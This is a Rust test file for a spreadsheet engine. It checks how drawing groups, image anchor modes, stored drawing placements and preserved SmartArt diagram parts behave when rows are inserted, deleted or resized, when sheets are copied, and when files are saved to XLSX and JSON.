    assert_eq!((a1.w, a1.h, b1.w, b1.h), (40.0, 40.0, 40.0, 40.0));
    assert_eq!(rect(&s, loose), l0);
    // Sizing the group (by `kind: "group"`) scales its members about its top-left corner.
    let g = s.doc().unwrap().wb.active().unwrap().drawing_rect(DrawingRef::Group(outer)).unwrap();
    s.execute("object.move", json!({"kind": "group", "id": outer, "width": g.w * 2.0, "height": g.h})).unwrap();
    let b2 = rect(&s, b);
    assert!((b2.w - 80.0).abs() < 0.01 && (b2.x - (g.x + (b1.x - g.x) * 2.0)).abs() < 0.01, "{b2:?}");
    // The group takes an anchor mode as a whole.
    s.execute("object.setAnchorMode", json!({"kind": "image", "id": a, "mode": "absolute"})).unwrap();
    {
        let sh = s.doc().unwrap().wb.active().unwrap();
        assert!(sh.images.iter().filter(|i| i.id != loose).all(|i| i.anchor.mode == AnchorMode::Absolute));
        assert!(sh.groups.iter().all(|g| g.anchor.mode == AnchorMode::Absolute));
        assert_eq!(sh.images.iter().find(|i| i.id == loose).unwrap().anchor.mode, AnchorMode::MoveAndSize);
    }
    // Deleting a member deletes the group with everything in it; undo brings it back.
    s.execute("object.delete", json!({"kind": "image", "id": b})).unwrap();
    {
        let sh = s.doc().unwrap().wb.active().unwrap();
        assert_eq!(sh.images.iter().map(|i| i.id).collect::<Vec<_>>(), vec![loose]);
        assert!(sh.groups.is_empty());
    }
    s.execute("edit.undo", json!({})).unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap();
    assert_eq!((sh.images.len(), sh.groups.len()), (3, 2));
    assert_eq!(sh.outer_group(DrawingRef::Group(inner)), Some(outer));
    // The groups' own boxes (kept on save for a rotated group) follow inserted rows and columns
    // with their members.
    s.execute("object.setAnchorMode", json!({"kind": "group", "id": outer, "mode": "moveOnly"})).unwrap();
    let cells = |s: &Session| {
        let sh = s.doc().unwrap().wb.active().unwrap();
        let group = |id| sh.drawing_group(id).unwrap().anchor.cell;
        (group(outer), group(inner), image_cell(s, a).unwrap(), image_cell(s, b).unwrap())
    };
    let before = cells(&s);
    s.execute("home.insertRows", json!({"rows": "1:1"})).unwrap();
    s.execute("home.insertColumns", json!({"cols": "A:A"})).unwrap();
    let after = cells(&s);
    let down_right = |c: CellRef| CellRef::new(c.row + 1, c.col + 1);
    assert_eq!(after, (down_right(before.0), down_right(before.1), down_right(before.2), down_right(before.3)));
}

#[test]
fn source_drawing_placement_shifts_or_drops_by_anchor_mode() {
    use DrawingPlacement::{Absolute, OneCell, TwoCell};
    use gridcraft_model::{AnchorMode, DrawingFile, DrawingMarker, DrawingPlacement, DrawingRef};
    let from = DrawingMarker { col: 1, row: 4, col_off: -22, row_off: 99 };
    let to = DrawingMarker { col: 2, row: 7, col_off: 23, row_off: -100 };
    let two = |edit: Option<&str>| TwoCell { from, to, edit_as: edit.map(str::to_owned) };
    for (mode, placement, retained_before) in [
        (AnchorMode::MoveAndSize, two(None), true),
        (AnchorMode::MoveAndSize, two(Some("twoCell")), true),
        (AnchorMode::MoveOnly, two(Some("oneCell")), true),
        (AnchorMode::Absolute, two(Some("absolute")), false),
        (AnchorMode::MoveOnly, OneCell { from, ext: (380_999, 381_111) }, true),
        (AnchorMode::Absolute, Absolute { pos: (609_600, 762_099), ext: (380_999, 381_111) }, true),
    ] {
        let mut s = s();
        let id = add_image(&mut s, "B5", mode);
        let r = DrawingRef::Image(id);
        let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
        let sh = wb.sheet_mut(0).unwrap();
        sh.drawing_files.insert(r, DrawingFile { anchor: sh.images[0].anchor, placement: placement.clone() });
        sh.drawing_names.insert(r, (67, "Source".into()));
        sh.drawing_order.insert(r, 3);
        s.execute("sheet.move", json!({"sheet": 0, "to": 1, "copy": true})).unwrap();
        let copy = s.doc().unwrap().wb.sheet(1).unwrap();
        let copied = DrawingRef::Image(copy.images[0].id);
        assert_ne!(r, copied);
        assert_eq!(copy.drawing_files[&copied].placement, placement);
        assert_eq!(copy.drawing_names[&copied], (67, "Source".into()));
        assert_eq!(copy.drawing_order[&copied], 3);

        let file = |s: &Session| s.doc().unwrap().wb.sheet(0).unwrap().drawing_files.get(&r).cloned();
        s.execute("home.insertRows", json!({"sheet": 0, "rows": "20:20"})).unwrap();
        assert_eq!(file(&s).unwrap().placement, placement);
        s.execute("home.insertRows", json!({"sheet": 0, "rows": "1:1"})).unwrap();
        assert_eq!(file(&s).is_some(), retained_before);
        let shift = |mut m: DrawingMarker| {
            m.row += 1;
            m
        };
        if let Some(f) = file(&s) {
            let shifted = match placement.clone() {
                TwoCell { from, to, edit_as } => TwoCell { from: shift(from), to: shift(to), edit_as },
                OneCell { from, ext } => OneCell { from: shift(from), ext },
                absolute @ Absolute { .. } => absolute,
            };
            assert_eq!(f.placement, shifted);
            assert_eq!(Some(f.anchor), s.doc().unwrap().wb.sheet(0).unwrap().raw_drawing_anchor(r));
        }
        s.execute("home.deleteRows", json!({"sheet": 0, "rows": "1:1"})).unwrap();
        assert_eq!(file(&s).map(|f| f.placement), retained_before.then_some(placement.clone()));
        s.execute("home.deleteRows", json!({"sheet": 0, "rows": "6:6"})).unwrap();
        assert_eq!(file(&s).is_some(), matches!(placement, Absolute { .. }));
    }
}

#[test]
fn opaque_group_member_moves_and_its_parts_follow_sheet_copy_and_delete() {
    use gridcraft_model::{AnchorMode, DrawingRef, OpaqueDrawing, OpaqueDrawingParts, PreservedPart, PreservedRel};
    use std::sync::Arc;

    let mut s = s();
    let image = add_image(&mut s, "B5", AnchorMode::MoveOnly);
    // Synthetic source payload; the XLSX reader/namespace/graph construction is tested separately.
    let source = r#"<xdr:graphicFrame xmlns:xdr="http://schemas.openxmlformats.org/drawingml/2006/spreadsheetDrawing" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main" xmlns:d="http://schemas.openxmlformats.org/drawingml/2006/diagram" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><xdr:nvGraphicFramePr><xdr:cNvPr id="3" name="Opaque"/><xdr:cNvGraphicFramePr/></xdr:nvGraphicFramePr><xdr:xfrm><a:off x="0" y="0"/><a:ext cx="381000" cy="381000"/></xdr:xfrm><a:graphic><a:graphicData uri="http://schemas.openxmlformats.org/drawingml/2006/diagram"><d:relIds r:dm="rId1" r:lo="rId2" r:qs="rId3" r:cs="rId4"/></a:graphicData></a:graphic></xdr:graphicFrame>"#;
    let types = ["diagramData", "diagramLayout", "diagramQuickStyle", "diagramColors"];
    let roots: Vec<_> = types
        .iter()
        .enumerate()
        .map(|(i, k)| PreservedRel {
            id: format!("rId{}", i + 1),
            rel_type: format!("http://schemas.openxmlformats.org/officeDocument/2006/relationships/{k}"),
            target: format!("xl/diagrams/{k}.xml"),
            external: false,
        })
        .collect();
    let parts = roots
        .iter()
        .zip(types)
        .map(|(r, k)| PreservedPart {
            name: r.target.clone(),
            content_type: "application/xml".into(),
            data: format!("<{k}/>").into_bytes().into(),
            ..Default::default()
        })
        .collect();
    let (id, group) = {
        let wb = Arc::make_mut(&mut s.doc_mut().unwrap().wb);
        let id = wb.next_object_id();
        let group = id + 1;
        let sh = wb.sheet_mut(0).unwrap();
        let anchor = sh.images[0].anchor;
        sh.opaque_drawings.push(OpaqueDrawing { id, anchor, xml: Arc::from(source), package: Arc::new(OpaqueDrawingParts { roots, parts }) });
        sh.groups.push(gridcraft_model::DrawingGroup {
            id: group,
            name: "Mixed".into(),
            anchor,
            child_offset: (0, 0),
            child_extent: (381000, 381000),
            flip: (false, false),
            rotation: 0,
            members: vec![DrawingRef::Opaque(id), DrawingRef::Image(image)],
            member_rotations: vec![],
            file: None,
        });
        sh.drawing_order.insert(DrawingRef::Group(group), 1);
        (id, group)
    };
    s.execute("home.insertRows", json!({"sheet": 0, "rows": "1:1"})).unwrap();
    s.execute("sheet.move", json!({"sheet": 0, "to": 1, "copy": true})).unwrap();
    let wb = &s.doc().unwrap().wb;
    let first = wb.sheet(0).unwrap();
    let copy = wb.sheet(1).unwrap();
    let kept = &copy.opaque_drawings[0];
    assert_eq!(first.opaque_drawings[0].anchor.cell.a1(), "B6");
    assert_eq!(kept.anchor, first.opaque_drawings[0].anchor);
    assert_ne!(kept.id, id);
    assert_ne!(copy.groups[0].id, group);
    assert_eq!(copy.groups[0].members[0], DrawingRef::Opaque(kept.id));
    assert_eq!(copy.drawing_order[&DrawingRef::Group(copy.groups[0].id)], 1);
    assert!(copy.object_ref(kept.id).is_none());
    let saved = gridcraft_xlsx::write_xlsx(wb).unwrap();
    let (reopened, _) = gridcraft_xlsx::read_xlsx(&saved).unwrap();
    let names = |wb: &gridcraft_model::Workbook, sheet| -> Vec<String> {
        let sh = wb.sheet(sheet).unwrap();
        let o = &sh.opaque_drawings[0];
        assert_eq!(o.anchor.cell.a1(), "B6");
        assert_eq!(sh.groups[0].members[0], DrawingRef::Opaque(o.id));
        o.package
            .roots
            .iter()
            .map(|r| {
                assert!(o.package.parts.iter().any(|p| p.name == r.target));
                r.target.clone()
            })
            .collect()
    };
    let original = names(&reopened, 0);
    let copied = names(&reopened, 1);
    assert_eq!((original.len(), copied.len()), (4, 4));
    assert!(original.iter().all(|n| !copied.contains(n)));
    s.execute("home.deleteSheet", json!({"sheet": 0})).unwrap();
    let saved = gridcraft_xlsx::write_xlsx(&s.doc().unwrap().wb).unwrap();
    let (only, _) = gridcraft_xlsx::read_xlsx(&saved).unwrap();
    assert_eq!(only.sheets.len(), 1);
    let kept = names(&only, 0);
    let zip = zip::ZipArchive::new(std::io::Cursor::new(saved)).unwrap();
    for part in original.iter().chain(&copied).filter(|p| !kept.contains(p)) {
        assert!(!zip.file_names().any(|n| n.is_ok_and(|n| n.as_ref() == part)), "stale closure part {part}");
    }
}

#[test]
fn json_drops_opaque_payloads_and_the_surviving_group_still_moves_and_saves() {
    use gridcraft_model::{AnchorMode, DrawingGroup, DrawingRef, OpaqueDrawing, OpaqueDrawingParts, PreservedPart};
    use std::sync::Arc;

    let mut session = s();
    let image = add_image(&mut session, "B5", AnchorMode::MoveOnly);
    let wb = Arc::make_mut(&mut session.doc_mut().unwrap().wb);
    let id = wb.next_object_id();
    let group = id + 1;
    let sh = wb.sheet_mut(0).unwrap();
    let anchor = sh.images[0].anchor;
    sh.opaque_drawings.push(OpaqueDrawing {
        id,
        anchor,
        xml: Arc::from("<opaque-test-payload/>"),
        package: Arc::new(OpaqueDrawingParts {
            roots: vec![],
            parts: vec![PreservedPart { name: "xl/opaque-test-part.xml".into(), ..Default::default() }],
        }),
    });
    sh.groups.push(DrawingGroup {
        id: group,
        name: "Mixed".into(),
        anchor,
        child_offset: (0, 0),
        child_extent: (381000, 381000),
        flip: (false, false),
        rotation: 0,
        member_rotations: vec![],
        members: vec![DrawingRef::Opaque(id), DrawingRef::Image(image)],
        file: None,
    });

    let saved = crate::io::save_bytes(wb, "book.json").unwrap();
    let text = std::str::from_utf8(&saved).unwrap();
    assert!(!text.contains("opaque_drawings") && !text.contains("opaque-test-"));
    let (mut opened, _) = crate::io::open_bytes("book.json", &saved).unwrap();
    let sh = opened.sheet_mut(0).unwrap();
    assert!(sh.opaque_drawings.is_empty());
    assert_eq!(sh.groups[0].members, [DrawingRef::Opaque(id), DrawingRef::Image(image)]);
    let from = sh.drawing_rect(DrawingRef::Group(group)).unwrap();
    sh.transform_group(group, from, gridcraft_model::ObjectRect { x: from.x + 64.0, ..from });
    let moved = sh.images[0].anchor;
    assert_ne!(moved.cell, anchor.cell);

    let saved = crate::io::save_bytes(&opened, "book.xlsx").unwrap();
    let (back, report) = gridcraft_xlsx::read_xlsx(&saved).unwrap();
    assert!(report.warnings.is_empty(), "{:?}", report.warnings);
    let sh = back.sheet(0).unwrap();
    assert!(sh.opaque_drawings.is_empty());
    assert_eq!(sh.images[0].anchor.cell, moved.cell);
    assert_eq!(sh.groups[0].members, [DrawingRef::Image(sh.images[0].id)]);
}

const SMARTART_REL: &str = "http://schemas.openxmlformats.org/officeDocument/2006/relationships";
const SMARTART_DATA: &str = r#"<dgm:dataModel xmlns:dgm="http://schemas.openxmlformats.org/drawingml/2006/diagram" xmlns:dsp="http://schemas.microsoft.com/office/drawing/2008/diagram"><dgm:extLst><dgm:ext uri="{C1}"><dsp:dataModelExt relId="rId6"/></dgm:ext></dgm:extLst></dgm:dataModel>"#;

/// A one-sheet package whose drawing groups a SmartArt diagram (`rId1`–`rId4`, cache backlink
/// `rId6`) with an editable rectangle.
fn smartart_package() -> Vec<u8> {
    use std::io::{Cursor, Write};
    let r = SMARTART_REL;
    let drawing = format!(
        r#"<xdr:wsDr xmlns:xdr="http://schemas.openxmlformats.org/drawingml/2006/spreadsheetDrawing" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main" xmlns:r="{r}"><xdr:twoCellAnchor><xdr:from><xdr:col>1</xdr:col><xdr:colOff>0</xdr:colOff><xdr:row>1</xdr:row><xdr:rowOff>0</xdr:rowOff></xdr:from><xdr:to><xdr:col>5</xdr:col><xdr:colOff>0</xdr:colOff><xdr:row>11</xdr:row><xdr:rowOff>0</xdr:rowOff></xdr:to><xdr:grpSp><xdr:nvGrpSpPr><xdr:cNvPr id="2" name="Mixed"/><xdr:cNvGrpSpPr/></xdr:nvGrpSpPr><xdr:grpSpPr><a:xfrm><a:off x="0" y="0"/><a:ext cx="2438400" cy="1905000"/><a:chOff x="0" y="0"/><a:chExt cx="2438400" cy="1905000"/></a:xfrm></xdr:grpSpPr><xdr:graphicFrame macro=""><xdr:nvGraphicFramePr><xdr:cNvPr id="3" name="Diagram 1"/><xdr:cNvGraphicFramePr/></xdr:nvGraphicFramePr><xdr:xfrm><a:off x="0" y="0"/><a:ext cx="1219200" cy="1905000"/></xdr:xfrm><a:graphic><a:graphicData uri="http://schemas.openxmlformats.org/drawingml/2006/diagram"><dgm:relIds xmlns:dgm="http://schemas.openxmlformats.org/drawingml/2006/diagram" r:dm="rId1" r:lo="rId2" r:qs="rId3" r:cs="rId4"/></a:graphicData></a:graphic></xdr:graphicFrame><xdr:sp macro="" textlink=""><xdr:nvSpPr><xdr:cNvPr id="4" name="Box"/><xdr:cNvSpPr/></xdr:nvSpPr><xdr:spPr><a:xfrm><a:off x="1219200" y="0"/><a:ext cx="1219200" cy="1905000"/></a:xfrm><a:prstGeom prst="rect"><a:avLst/></a:prstGeom></xdr:spPr><xdr:txBody><a:bodyPr/><a:p><a:r><a:t>Box</a:t></a:r></a:p></xdr:txBody></xdr:sp></xdr:grpSp><xdr:clientData/></xdr:twoCellAnchor></xdr:wsDr>"#
    );
    let rel = |id: &str, ty: &str, target: &str| format!(r#"<Relationship Id="{id}" Type="{ty}" Target="{target}"/>"#);
    let rels = |items: &[String]| {
        format!(r#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">{}</Relationships>"#, items.concat())
    };
    let parts = [
        (
            "[Content_Types].xml",
            r#"<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="png" ContentType="image/png"/><Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/><Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/><Override PartName="/xl/drawings/drawing1.xml" ContentType="application/vnd.openxmlformats-officedocument.drawing+xml"/></Types>"#.to_string(),
        ),
        ("_rels/.rels", rels(&[rel("rId1", &format!("{r}/officeDocument"), "xl/workbook.xml")])),
        ("xl/workbook.xml", format!(r#"<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="{r}"><sheets><sheet name="Data" sheetId="1" r:id="rId1"/></sheets></workbook>"#)),
        ("xl/_rels/workbook.xml.rels", rels(&[rel("rId1", &format!("{r}/worksheet"), "worksheets/sheet1.xml")])),
        ("xl/worksheets/sheet1.xml", format!(r#"<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="{r}"><sheetData/><drawing r:id="rId1"/></worksheet>"#)),
        ("xl/worksheets/_rels/sheet1.xml.rels", rels(&[rel("rId1", &format!("{r}/drawing"), "../drawings/drawing1.xml")])),
        ("xl/drawings/drawing1.xml", drawing),
        (
            "xl/drawings/_rels/drawing1.xml.rels",
            rels(&[
                rel("rId1", &format!("{r}/diagramData"), "../diagrams/data1.xml"),
                rel("rId2", &format!("{r}/diagramLayout"), "../diagrams/layout1.xml"),
                rel("rId3", &format!("{r}/diagramQuickStyle"), "../diagrams/quickStyle1.xml"),
                rel("rId4", &format!("{r}/diagramColors"), "../diagrams/colors1.xml"),
                rel("rId6", "http://schemas.microsoft.com/office/2007/relationships/diagramDrawing", "../diagrams/drawing1.xml"),
            ]),
        ),
        ("xl/diagrams/data1.xml", SMARTART_DATA.to_string()),
        ("xl/diagrams/layout1.xml", "<layout-bytes/>".into()),
        ("xl/diagrams/quickStyle1.xml", "<style-bytes/>".into()),
        ("xl/diagrams/colors1.xml", "<colors-bytes/>".into()),
        ("xl/diagrams/drawing1.xml", format!(r#"<dsp:drawing xmlns:dsp="http://schemas.microsoft.com/office/drawing/2008/diagram" xmlns:r="{r}"><dsp:spTree><dsp:pic r:embed="rId1"/></dsp:spTree></dsp:drawing>"#)),
        ("xl/diagrams/_rels/drawing1.xml.rels", rels(&[rel("rId1", &format!("{r}/image"), "../media/cached.png")])),
        ("xl/media/cached.png", "cached png bytes".into()),
    ];
    let mut zip = zip::ZipWriter::new(Cursor::new(Vec::new()));
    for (name, data) in parts {
        zip.start_file(name, zip::write::SimpleFileOptions::default()).unwrap();
        zip.write_all(data.as_bytes()).unwrap();
    }
    zip.finish().unwrap().into_inner()
}

/// The parts of a saved package, by name.
fn package_parts(bytes: &[u8]) -> std::collections::HashMap<String, Vec<u8>> {
    use std::io::Read;
    let mut zip = zip::ZipArchive::new(std::io::Cursor::new(bytes)).unwrap();
    (0..zip.len())
        .map(|i| {
            let mut f = zip.by_index(i).unwrap();
            let mut data = Vec::new();
            f.read_to_end(&mut data).unwrap();
            (f.name().unwrap().to_string(), data)
        })
        .collect()
}

/// A part's relationships as (id, type, resolved target or external target, external).
type PartRels = Vec<(String, String, String, bool)>;

/// The relationships of `part`.
fn part_rels(parts: &std::collections::HashMap<String, Vec<u8>>, part: &str) -> PartRels {
    let (dir, file) = part.rsplit_once('/').unwrap_or(("", part));
    let Some(xml) = parts.get(&format!("{dir}/_rels/{file}.rels")) else { return vec![] };
    let xml = std::str::from_utf8(xml).unwrap();
    let attr = |el: &str, name: &str| el.split_once(&format!(" {name}=\"")).map(|(_, v)| v[..v.find('"').unwrap()].replace("&amp;", "&"));
    xml.split("<Relationship ")
        .skip(1)
        .map(|el| {
            let el = &format!(" {el}");
            let external = attr(el, "TargetMode").as_deref() == Some("External");
            let target = attr(el, "Target").unwrap();
            let resolved = if external || target.starts_with('#') {
                target
            } else {
                let mut path: Vec<&str> = if target.starts_with('/') { vec![] } else { dir.split('/').filter(|s| !s.is_empty()).collect() };
                for seg in target.trim_start_matches('/').split('/') {
                    if seg == ".." {
                        path.pop();
                    } else {
                        path.push(seg);
                    }
                }
                path.join("/")
            };
            (attr(el, "Id").unwrap(), attr(el, "Type").unwrap(), resolved, external)
        })
        .collect()
}

/// Each sheet's drawing: every `r:` reference resolves, every internal target exists, and no
/// relationship ID repeats. Returns (drawing part, its XML, its relationships) per sheet.
fn resolved_drawings(bytes: &[u8]) -> Vec<(String, String, PartRels)> {
    let parts = package_parts(bytes);
    let mut sheets: Vec<_> = parts.keys().filter(|n| n.starts_with("xl/worksheets/sheet") && n.ends_with(".xml")).cloned().collect();
    sheets.sort();
    let mut out = vec![];
    for sheet in sheets {
        let Some((_, _, drawing, _)) = part_rels(&parts, &sheet).into_iter().find(|r| r.1.ends_with("/drawing")) else { continue };
        let xml = String::from_utf8(parts[&drawing].clone()).unwrap();
        let rels = part_rels(&parts, &drawing);
        let mut ids = std::collections::HashSet::new();
        for (id, _, target, external) in &rels {
            assert!(ids.insert(id.clone()), "{drawing}: duplicate {id}");
            assert!(*external || target.starts_with('#') || parts.contains_key(target), "{drawing}: dangling {id} -> {target}");
        }
        let mut rest = xml.as_str();
        while let Some(i) = rest.find(" r:") {
            rest = &rest[i + 3..];
            let (_, tail) = rest.split_once("=\"").unwrap();
            let id = &tail[..tail.find('"').unwrap()];
            assert!(ids.contains(id), "{drawing}: {id} names no relationship");
        }
        out.push((drawing, xml, rels));
    }
    out
}

/// A copied sheet's kept SmartArt has its own diagram parts, and the cached layout its data part
/// names by `dsp:dataModelExt/@relId` is a relationship of the copy's own drawing.
#[test]
fn a_copied_smartart_keeps_its_cache_backlink_on_its_own_drawing() {
    let mut s = Session::new();
    s.execute("file.open", json!({"name": "smart.xlsx", "base64": crate::io::base64_encode(&smartart_package())})).unwrap();
    s.execute("sheet.move", json!({"sheet": 0, "to": 1, "copy": true})).unwrap();
    let wb = &s.doc().unwrap().wb;
    assert_eq!((wb.sheet(0).unwrap().opaque_drawings.len(), wb.sheet(1).unwrap().opaque_drawings.len()), (1, 1));
    let saved = crate::io::save_bytes(wb, "smart.xlsx").unwrap();
    let parts = package_parts(&saved);
    let drawings = resolved_drawings(&saved);
    assert_eq!(drawings.len(), 2);
    let mut caches = vec![];
    let mut data_parts = vec![];
    for (drawing, xml, rels) in &drawings {
        assert!(xml.contains(r#"r:dm="rId1" r:lo="rId2" r:qs="rId3" r:cs="rId4""#), "{drawing}: {xml}");
        let find = |id: &str| rels.iter().find(|r| r.0 == id).unwrap_or_else(|| panic!("{drawing}: no {id} in {rels:?}"));
        let data = &find("rId1").2;
        assert_eq!(parts[data], SMARTART_DATA.as_bytes(), "{drawing}");
        let cache = find("rId6");
        assert!(cache.1.ends_with("/diagramDrawing") && !cache.3, "{drawing}: {cache:?}");
        let cached = part_rels(&parts, &cache.2);
        assert_eq!(parts[&cached[0].2], b"cached png bytes");
        caches.push(cache.2.clone());
        data_parts.push(data.clone());
    }
    assert_ne!(caches[0], caches[1], "each sheet's drawing has its own cache part");
    assert_ne!(data_parts[0], data_parts[1], "each sheet's drawing has its own data part");
    // Reopened, both sheets still keep their diagram, grouped with the rectangle.
    let (back, warnings) = crate::io::open_bytes("smart.xlsx", &saved).unwrap();
    for sh in &back.sheets {
        assert_eq!(sh.opaque_drawings.len(), 1, "{warnings:?}");
        assert_eq!(sh.groups[0].members[0], gridcraft_model::DrawingRef::Opaque(sh.opaque_drawings[0].id));
    }
}

#[test]
fn source_group_placement_survives_copy_and_only_safe_line_edits() {
    use gridcraft_model::{AnchorMode, DrawingFile, DrawingGroup, DrawingMarker, DrawingPlacement, DrawingRef, GroupFile, GroupFileMember};
    let mut s = s();
    let id = add_image(&mut s, "B5", AnchorMode::MoveOnly);
    let (outer, inner) = {
        let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
        let inner = wb.next_object_id();
        let outer = inner + 1;
        let sh = wb.sheet_mut(0).unwrap();
        let anchor = sh.images[0].anchor;
        let extent = (381000, 381000);
        for (id, name, member) in [(inner, "Inner", DrawingRef::Image(id)), (outer, "Outer", DrawingRef::Group(inner))] {
            sh.groups.push(DrawingGroup {
                id,
                name: name.into(),
                anchor,
                child_offset: (0, 0),
                child_extent: extent,
                flip: (false, false),
                rotation: 0,
                member_rotations: vec![],
                members: vec![member],
                file: Some(GroupFile {
                    anchor,
                    off: (0, 0),
                    ext: extent,
                    child_offset: (0, 0),
                    child_extent: extent,
                    model_child_offset: (0, 0),
                    model_child_extent: extent,
                    fields: [true; 4],
                    has_transform: true,
                    edited: false,
                    held_collapse: [None; 2],
                    sort_lost_collapsed_rows: false,
                    complete: true,
                    flip: (false, false),
                    rotation: 0,
                    member_rotations: vec![],
                    members: vec![GroupFileMember {
                        reference: member,
                        anchor,
                        transform: Some(gridcraft_model::ChildTransform { ext: extent, ..Default::default() }),
                    }],
                }),
            });
        }
        // The negative offset places the file marker several rows before the named row.
        let from = DrawingMarker { col: 1, row: 4, col_off: 0, row_off: -600_000 };
        sh.drawing_files.insert(DrawingRef::Group(outer), DrawingFile { anchor, placement: DrawingPlacement::OneCell { from, ext: extent } });
        (outer, inner)
    };
    s.execute("sheet.move", json!({"sheet": 0, "to": 1, "copy": true})).unwrap();
    {
        let original = s.doc().unwrap().wb.sheet(0).unwrap();
        let copy = s.doc().unwrap().wb.sheet(1).unwrap();
        let g = copy.groups.iter().find(|g| g.name == "Outer").unwrap();
        let f = copy.source_group(g).unwrap();
        assert_ne!(g.id, outer);
        assert_ne!(f.members[0].reference, DrawingRef::Group(inner));
        assert_eq!(copy.drawing_files[&DrawingRef::Group(g.id)].placement, original.drawing_files[&DrawingRef::Group(outer)].placement);
    }
    s.execute("home.insertRows", json!({"sheet": 0, "rows": "1:1"})).unwrap();
    {
        let sh = s.doc().unwrap().wb.sheet(0).unwrap();
        let g = sh.drawing_group(outer).unwrap();
        let DrawingPlacement::OneCell { from, .. } = sh.drawing_files[&DrawingRef::Group(outer)].placement else { panic!("lost one-cell spelling") };
        assert_eq!((from.row, from.row_off), (5, -600_000));
        assert_eq!(sh.source_group(g).unwrap().members[0].anchor.cell.row, 5);
        assert_eq!(sh.source_group(sh.drawing_group(inner).unwrap()).unwrap().members[0].anchor.cell.row, 5);
    }
    s.execute("home.deleteRows", json!({"sheet": 0, "rows": "4:4"})).unwrap();
    let sh = s.doc().unwrap().wb.sheet(0).unwrap();
    assert!(!sh.drawing_files.contains_key(&DrawingRef::Group(outer)));
    assert!(sh.source_group(sh.drawing_group(outer).unwrap()).is_none());
    assert!(sh.source_group(sh.drawing_group(inner).unwrap()).is_none());
}

/// Changing the size or visibility of a line under (or, for a fixed object, before) a source
/// placement moves or resizes the object the user sees without changing its anchor: the stored
/// markers must not be written for it any more. Undo brings them back with the old lines.
#[test]
fn source_drawing_placement_drops_when_its_lines_are_resized_or_hidden() {
    use gridcraft_model::{AnchorMode, DrawingFile, DrawingMarker, DrawingPlacement, DrawingRef};
    let from = DrawingMarker { col: 1, row: 4, col_off: 0, row_off: 0 };
    let to = DrawingMarker { col: 2, row: 7, col_off: 23, row_off: 100 };
    let moving = DrawingPlacement::TwoCell { from, to, edit_as: None };
    let fixed = DrawingPlacement::Absolute { pos: (609_600, 762_000), ext: (381_000, 381_000) };
    for (mode, placement, command, params, kept) in [
        (AnchorMode::MoveAndSize, &moving, "home.rowHeight", json!({"sheet": 0, "rows": "12:12", "height": 50}), true),
        (AnchorMode::MoveAndSize, &moving, "home.rowHeight", json!({"sheet": 0, "rows": "2:2", "height": 50}), true),
        (AnchorMode::MoveAndSize, &moving, "home.rowHeight", json!({"sheet": 0, "rows": "6:6", "height": 50}), false),
        (AnchorMode::MoveAndSize, &moving, "home.rowHeight", json!({"sheet": 0, "rows": "7:7", "height": 0}), false),
        (AnchorMode::MoveAndSize, &moving, "home.columnWidth", json!({"sheet": 0, "cols": "B:B", "width": 120}), false),
        (AnchorMode::MoveAndSize, &moving, "home.columnWidth", json!({"sheet": 0, "cols": "H:H", "width": 120}), true),
        (AnchorMode::Absolute, &fixed, "home.rowHeight", json!({"sheet": 0, "rows": "2:2", "height": 50}), false),
        (AnchorMode::Absolute, &fixed, "home.columnWidth", json!({"sheet": 0, "cols": "A:A", "width": 120}), false),
        (AnchorMode::Absolute, &fixed, "home.rowHeight", json!({"sheet": 0, "rows": "12:12", "height": 50}), true),
    ] {
        let mut s = s();
        let id = add_image(&mut s, "B5", mode);
        let r = DrawingRef::Image(id);
        let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
        let sh = wb.sheet_mut(0).unwrap();
        sh.drawing_files.insert(r, DrawingFile { anchor: sh.images[0].anchor, placement: placement.clone() });
        let has = |s: &Session| s.doc().unwrap().wb.sheet(0).unwrap().drawing_files.contains_key(&r);
        s.execute(command, params.clone()).unwrap();
        assert_eq!(has(&s), kept, "{mode:?} {command} {params}");
        s.execute("edit.undo", json!({})).unwrap();
        assert!(has(&s), "undo restores the placement with the lines");
    }
}

#[test]
fn disjoint_height_changes_keep_the_untouched_drawing_placement() {
    use gridcraft_model::{AnchorMode, DrawingFile, DrawingMarker, DrawingPlacement, DrawingRef};
    let mut s = s();
    let r = DrawingRef::Image(add_image(&mut s, "B5", AnchorMode::MoveOnly));
    let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
    let from = DrawingMarker { col: 1, row: 4, col_off: 0, row_off: 0 };
    sh.drawing_files.insert(r, DrawingFile { anchor: sh.images[0].anchor, placement: DrawingPlacement::OneCell { from, ext: (381_000, 381_000) } });
    s.execute("home.rowHeight", json!({"rows": "2:2,12:12", "height": 50})).unwrap();
    assert!(s.doc().unwrap().wb.sheet(0).unwrap().drawing_files.contains_key(&r));
}

#[test]
fn line_resize_checks_the_named_marker_as_well_as_its_physical_position() {
    use gridcraft_model::{AnchorMode, DrawingFile, DrawingMarker, DrawingPlacement, DrawingRef};
    let mut s = s();
    let r = DrawingRef::Image(add_image(&mut s, "B5", AnchorMode::MoveAndSize));
    let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
    let from = DrawingMarker { col: 1, row: 4, col_off: 0, row_off: 0 };
    let row_off = ((sh.row_top(4) - sh.row_top(10) + 40.0) * 9525.0).round() as i64;
    let to = DrawingMarker { row: 10, row_off, ..from };
    sh.drawing_files.insert(r, DrawingFile { anchor: sh.images[0].anchor, placement: DrawingPlacement::TwoCell { from, to, edit_as: None } });
    s.execute("home.rowHeight", json!({"rows": "9:9", "height": 50})).unwrap();
    assert!(!s.doc().unwrap().wb.sheet(0).unwrap().drawing_files.contains_key(&r));
}

